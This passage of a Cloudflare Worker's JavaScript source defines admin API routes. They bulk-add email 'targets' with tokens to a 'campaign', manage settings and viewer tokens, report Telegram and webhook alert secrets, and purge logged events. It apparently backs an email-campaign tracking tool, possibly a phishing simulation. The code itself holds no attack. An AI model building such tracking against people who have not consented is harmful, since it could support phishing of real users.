      if (!items.length) return noStoreJson({ error: "targets array is required" }, 400);
      let campaignCreated = false;
      if (!(await getCampaign(env, campaign))) {
        await saveCampaign(env, { name: campaign });
        campaignCreated = true;
      }
      let added = 0, skipped = 0;
      for (const item of items.slice(0, 2000)) {
        const email = typeof item === "string" ? item : item && item.email;
        if (!email) continue;
        try {
          const res = await addTarget(env, {
            campaign,
            email: String(email).slice(0, 300),
            name: item && item.name ? String(item.name).slice(0, 300) : "",
            token: item && item.token ? String(item.token).slice(0, 64) : "",
          });
          if (res.created) added += 1; else skipped += 1;
        } catch (err) {
          skipped += 1;
        }
      }
      return noStoreJson({ ok: true, added, skipped, campaign_created: campaignCreated });
    }

    const targetPath = path.match(/^\/api\/targets\/(\d+)$/);
    if (targetPath && method === "DELETE") {
      const guard = roleGuard(role, true);
      if (guard) return guard;
      const deleted = await deleteTarget(env, targetPath[1]);
      return noStoreJson({ ok: true, deleted });
    }

    // ---- settings ----
    if (path === "/api/settings" && method === "GET") {
      const guard = roleGuard(role, false);
      if (guard) return guard;
      const view = { ...settings };
      view.turnstile_secret_set = Boolean(view.turnstile_secret);
      view.viewer_token_set = Boolean(view.viewer_token);
      view.turnstile_secret = "";
      view.viewer_token = "";
      return noStoreJson({
        role,
        settings: view,
        secrets_configured: {
          telegram: Boolean(env.TELEGRAM_BOT_TOKEN && env.TELEGRAM_CHAT_ID),
          webhook: Boolean(env.NOTIFY_WEBHOOK),
          data_key: Boolean(env.DATA_KEY),
          viewer_token_env: Boolean(env.VIEWER_TOKEN),
        },
        role_notes: {
          admin_token_rotation: "wrangler secret put ADMIN_TOKEN",
        },
      });
    }

    if (path === "/api/settings" && method === "POST") {
      const guard = roleGuard(role, true);
      if (guard) return guard;
      const body = await readJson(request);
      if (!body) return noStoreJson({ error: "invalid json" }, 400);
      const patch = {};
      for (const key of SETTING_KEYS) {
        if (!(key in body)) continue;
        const value = body[key];
        if (SECRET_SETTINGS.has(key) && (value === "" || value === null || value === undefined)) continue;
        patch[key] = value;
      }
      await saveSettings(env, patch);
      return noStoreJson({ ok: true });
    }

    if (path === "/api/viewer-token" && method === "POST") {
      const guard = roleGuard(role, true);
      if (guard) return guard;
      const { randomToken } = await import("./lib/util.js");
      const viewerToken = randomToken(24);
      await saveSettings(env, { viewer_token: viewerToken });
      return noStoreJson({ ok: true, viewer_token: viewerToken });
    }

    if (path === "/api/purge" && method === "POST") {
      const guard = roleGuard(role, true);
      if (guard) return guard;
      const body = (await readJson(request)) || {};
      const days = body.days !== undefined ? body.days : settings.retention_days;
      const deleted = await purgeExpired(env, days);
      return noStoreJson({ ok: true, deleted });
    }

    if (path === "/api/clear" && method === "POST") {
      const guard = roleGuard(role, true);
      if (guard) return guard;
      await env.DB.prepare("DELETE FROM events").run();
      return noStoreJson({ ok: true });
    }

    return textResponse("Not Found", 404);
  },

  async scheduled(event, env, ctx) {
    if (!env.DB) return;
    const run = async () => {
      try {
        await ensureSchema(env.DB);
        const settings = await getSettings(env);
        await purgeExpired(env, settings.retention_days);
        // Housekeeping: drop stale rate-limit buckets (older than one hour).
        await env.DB.prepare("DELETE FROM rate_limits WHERE window_start < ?").bind(Math.floor(Date.now() / 1000) - 3600).run();
      } catch (err) {
        console.error("scheduled maintenance failed", err);
      }
    };
    if (ctx && typeof ctx.waitUntil === "function") ctx.waitUntil(run()); else await run();
  },
};
